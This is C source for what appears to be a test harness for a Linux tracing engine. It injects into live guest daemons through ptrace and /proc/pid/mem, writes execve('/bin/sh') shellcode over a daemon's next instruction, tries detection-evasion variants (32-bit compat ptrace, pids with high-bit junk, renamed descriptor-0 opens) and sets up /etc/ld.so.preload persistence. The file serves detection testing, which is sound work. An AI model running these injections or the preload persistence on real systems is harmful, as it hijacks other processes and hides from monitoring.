/* linj.c : runs one of akamai/Linux-Process-Injection's own examples, or a small composition of its primitives,
 * against a daemon of the guest's that the sample did not start. The technique is the part of the program's own
 * name after "linj-" (or argv[1]).
 *
 * The examples are compiled as they are, each with its main renamed (-Dmain=ex_...): this file only chooses the
 * victim, which their command line would have named, and leaves markers in /tmp/nv (empty files whose names say
 * what happened; filetracer puts them in the trace).
 */
#define _GNU_SOURCE
#include <dirent.h>
#include <errno.h>
#include <fcntl.h>
#include <libgen.h>
#include <signal.h>
#include <stdarg.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ptrace.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/types.h>
#include <sys/uio.h>
#include <sys/user.h>
#include <sys/wait.h>
#include <unistd.h>

#include "akamai/src/procfs_utils.h"
#include "akamai/src/ptrace_primitives.h"

int ex_setregs(int argc, const char *argv[]);    /* procfs_write_ptrace_setregs.c */
int ex_stack(int argc, const char *argv[]);      /* ptrace_write_proc_writev_overwrite_stack.c */
int ex_procfs(int argc, const char *argv[]);     /* procfs_write_procfs_overwrite_rip.c */
int ex_got(int argc, const char *argv[]);        /* ptrace_write_proc_writev_overwrite_got.c */

extern const unsigned char libnv_start[], libnv_end[];      /* libnv.so, for "preload" */

/* shell-storm 806, execve("/bin/sh"), as the examples have it, behind two nops */
static const char *NOPS_SHELLCODE = "\x90\x90"
    "\x31\xc0\x48\xbb\xd1\x9d\x96\x91\xd0\x8c\x97\xff\x48\xf7\xdb\x53\x54\x5f\x99\x52\x57\x54\x5e\xb0\x3b\x0f\x05";

static void mark(const char *fmt, ...)
{
    char name[200], path[240];
    va_list ap;
    va_start(ap, fmt);
    vsnprintf(name, sizeof name, fmt, ap);
    va_end(ap);
    snprintf(path, sizeof path, "/tmp/nv/%s", name);
    int fd = open(path, O_CREAT | O_WRONLY, 0644);
    if (fd >= 0)
        close(fd);
}

/* The first process of one of these names that is not ours: daemons of the desktop session and of the system that
 * sit in poll() and that the guest can do without */
static long find_victim(char *found, size_t len)
{
    static const char *names[] = { "gsd-printer", "gsd-wacom", "gsd-smartcard", "gsd-rfkill", "gsd-sharing",
                                   "gsd-sound", "colord", "upowerd", NULL };
    for (int i = 0; names[i]; i++) {
        DIR *d = opendir("/proc");
        struct dirent *e;
        while (d && (e = readdir(d))) {
            char path[64], comm[32] = "";
            long pid = strtol(e->d_name, NULL, 10);
            if (pid <= 1 || pid == getpid())
                continue;
            snprintf(path, sizeof path, "/proc/%ld/comm", pid);
            FILE *f = fopen(path, "r");
            if (!f)
                continue;
            if (fgets(comm, sizeof comm, f))
                comm[strcspn(comm, "\n")] = 0;
            fclose(f);
            if (!strcmp(comm, names[i])) {
                closedir(d);
                snprintf(found, len, "%s", comm);
                return pid;
            }
        }
        if (d)
            closedir(d);
    }
    return 0;
}

/* A thread of `pid` that is not its first */
static long other_thread(long pid)
{
    char path[64];
    snprintf(path, sizeof path, "/proc/%ld/task", pid);
    DIR *d = opendir(path);
    struct dirent *e;
    long tid = 0;
    while (d && (e = readdir(d))) {
        long t = strtol(e->d_name, NULL, 10);
        if (t > 0 && t != pid) {
            tid = t;
            break;
        }
    }
    if (d)
        closedir(d);
    return tid;
}

/* ptrace as a 32-bit process calls it: the i386 entry (26), which a 64-bit process reaches with int 0x80 */
static long ptrace32(long request, long pid, long addr, long data)
{
    long ret;
    __asm__ volatile("int $0x80" : "=a"(ret) : "a"(26L), "b"(request), "c"(pid), "d"(addr), "S"(data)
                     : "memory", "r8", "r9", "r10", "r11");
    return ret;
}

static int by_poketext_alone(long pid)
{
    /* Code written over the instruction the victim will go on at, and nothing else: no register is set */
    kill(pid, SIGSTOP);
    long rip = procfs_get_rip(pid);
    mark("poke-rip-%lx", rip);
    ptrace_poketext_write(pid, rip - 2, NOPS_SHELLCODE);     /* attaches */
    long rc = ptrace(PTRACE_DETACH, pid, NULL, NULL);
    kill(pid, SIGCONT);
    return (int)rc;
}

/* Where a 32-bit tracer is given what it asks for: below 4 GiB, as everything of a static program is */
static unsigned int flags32;

static int by_compat(long pid)
{
    int status = 0;
    long a = ptrace32(16 /* PTRACE_ATTACH */, pid, 0, 0);
    waitpid(pid, &status, __WALL);
    /* An address a 64-bit victim has nothing at: the write fails, the call is made */
    long p = ptrace32(5 /* PTRACE_POKEDATA */, pid, 0x10000, 0x9090909090909090L);
    /* The victim's flags as a 32-bit tracer has them (offset 56 of its registers), put back as they were:
       a register write that is made, and changes nothing */
    long g = ptrace32(3 /* PTRACE_PEEKUSER */, pid, 56, (long)&flags32);
    long u = g ? g : ptrace32(6 /* PTRACE_POKEUSER */, pid, 56, (long)flags32);
    long d = ptrace32(17 /* PTRACE_DETACH */, pid, 0, 0);
    mark("compat-attach-%ld-poke-%ld-peekuser-%ld-pokeuser-%ld-detach-%ld", a, p, g, u, d);
    return (int)a;
}

/* ptrace with something in the upper half of the register its `pid` is in. The kernel takes a pid_t, the low 32
 * bits, so the call is of the same thread: what reads the register whole names a thread that does not exist */
static long ptrace_high(long request, long pid, long addr, long data)
{
    long ret = syscall(SYS_ptrace, request, pid | (0x5aL << 32), addr, data);
    return ret < 0 ? -errno : ret;
}

static int by_high(long pid)
{
    int status = 0;
    long word = 0;
    long a = ptrace_high(PTRACE_ATTACH, pid, 0, 0);
    waitpid(pid, &status, __WALL);
    long rip = procfs_get_rip(pid);
    /* The instruction the victim will go on at, written back as it is: a write into its code that is made, and
       changes nothing (the system call stores what it read where `data` says) */
    long g = ptrace_high(PTRACE_PEEKTEXT, pid, rip, (long)&word);
    long p = g ? g : ptrace_high(PTRACE_POKETEXT, pid, rip, word);
    long d = ptrace_high(PTRACE_DETACH, pid, 0, 0);
    mark("high-attach-%ld-peek-%ld-poke-%ld-detach-%ld", a, g, p, d);
    return (int)(a ? a : p);
}

/* The victim's memory opened by a name that is not its own, as descriptor 0, and the instruction it will go on at
 * written back as it is through that descriptor: a write that is made and changes nothing. The open's record has
 * the other name, and the engine prints no descriptor in a record of descriptor 0 */
static int by_fd0(long pid)
{
    char path[80];
    long word = 0;
    kill(pid, SIGSTOP);
    long rip = procfs_get_rip(pid);
    snprintf(path, sizeof path, "/proc/self/root/proc/%ld/mem", pid);
    close(0);
    int fd = open(path, O_RDWR);
    long g = fd < 0 ? -errno : pread(fd, &word, sizeof word, rip);
    long p = g != (long)sizeof word ? -1 : pwrite(fd, &word, sizeof word, rip);
    kill(pid, SIGCONT);
    mark("fd0-fd-%d-read-%ld-wrote-%ld", fd, g, p);
    return fd == 0 && p == (long)sizeof word ? 0 : 1;
}

/* Nothing can be written: descriptors of the victim's memory and of libc that allow no read and no write (O_PATH),
 * asked for together with O_RDWR. Both opens are made; the write through the first is refused */
static int by_opath(long pid)
{
    char path[64], byte = 0;
    snprintf(path, sizeof path, "/proc/%ld/mem", pid);
    int m = open(path, O_PATH | O_RDWR);
    int l = open("/lib/x86_64-linux-gnu/libc.so.6", O_PATH | O_RDWR);
    int e = m >= 0 && write(m, &byte, 1) < 0 ? errno : 0;
    mark("opath-mem-%d-libc-%d-write-errno-%d", m, l, e);
    return m >= 0 && l >= 0 && e ? 0 : 1;
}

static int by_denied(long pid)
{
    /* As a user that may do none of it: every call is made, and the kernel refuses each */
    struct user_regs_struct regs;
    char path[64], bytes[8] = "\x90\x90\x90\x90\x90\x90\x90";
    struct iovec local = { bytes, sizeof bytes }, remote = { (void *)0x10000, sizeof bytes };
    if (setresgid(65534, 65534, 65534) || setresuid(65534, 65534, 65534))
        return -errno;
    snprintf(path, sizeof path, "/proc/%ld/mem", pid);
    int e_open = open(path, O_RDWR) < 0 ? errno : 0;
    memset(&regs, 0, sizeof regs);
    int e_regs = ptrace(PTRACE_SETREGS, pid, NULL, &regs) < 0 ? errno : 0;
    int e_poke = ptrace(PTRACE_POKETEXT, pid, (void *)0x10000, (void *)0x9090909090909090L) < 0 ? errno : 0;
    int e_vm = process_vm_writev(pid, &local, 1, &remote, 1, 0) < 0 ? errno : 0;
    mark("denied-uid-%d-open-%d-setregs-%d-poke-%d-writev-%d", (int)getuid(), e_open, e_regs, e_poke, e_vm);
    return e_open && e_regs && e_poke && e_vm ? 0 : 1;
}

static int by_preload(void)
{
    /* A library of ours where every new process of the guest loads it, and a service started again by systemd */
    const char *lib = "/usr/local/lib/libnv.so";
    int fd = open(lib, O_CREAT | O_WRONLY | O_TRUNC, 0755);
    if (fd < 0)
        return -errno;
    ssize_t n = write(fd, libnv_start, libnv_end - libnv_start);
    close(fd);
    fd = open("/etc/ld.so.preload", O_CREAT | O_WRONLY | O_TRUNC, 0644);
    if (fd < 0)
        return -errno;
    dprintf(fd, "%s\n", lib);
    close(fd);
    mark("preload-wrote-%zd", n);
    int rc = system("systemctl restart upower.service");
    mark("preload-restart-%d", rc);
    return rc;
}

int main(int argc, char **argv)
{
    char *me = basename(argv[0]), victim_name[32] = "";
    const char *tech = argc > 1 ? argv[1] : (strchr(me, '-') ? strchr(me, '-') + 1 : "");
    mkdir("/tmp/nv", 0777);
    chmod("/tmp/nv", 0777);         /* "denied" leaves its markers as another user */
    mark("begin-%s-pid-%d", tech, getpid());
    sleep(8);                       /* the hooks are armed */

    int rc = -1;
    if (!strcmp(tech, "preload")) {
        rc = by_preload();
    } else {
        long pid = find_victim(victim_name, sizeof victim_name), target = pid;
        if (!pid) {
            mark("no-victim");
            return 1;
        }
        if (!strcmp(tech, "tid"))
            target = other_thread(pid);
        mark("victim-%s-pid-%ld-target-%ld", victim_name, pid, target);
        char number[24];
        snprintf(number, sizeof number, "%ld", target);
        const char *av[] = { argv[0], number, NULL };
        if (!target)
            mark("no-second-thread");
        else if (!strcmp(tech, "setregs") || !strcmp(tech, "tid"))
            rc = ex_setregs(2, av);
        else if (!strcmp(tech, "stack"))
            rc = ex_stack(2, av);
        else if (!strcmp(tech, "procfs"))
            rc = ex_procfs(2, av);
        else if (!strcmp(tech, "got"))
            rc = ex_got(2, av);
        else if (!strcmp(tech, "poke"))
            rc = by_poketext_alone(pid);
        else if (!strcmp(tech, "compat"))
            rc = by_compat(pid);
        else if (!strcmp(tech, "high"))
            rc = by_high(pid);
        else if (!strcmp(tech, "fd0"))
            rc = by_fd0(pid);
        else if (!strcmp(tech, "opath"))
            rc = by_opath(pid);
        else if (!strcmp(tech, "denied"))
            rc = by_denied(pid);
        else
            mark("unknown-technique");
    }
    mark("after-%s-rc-%d", tech, rc);
    sleep(20);                      /* what the victim does now is in the trace */
    mark("end");
    return 0;
}
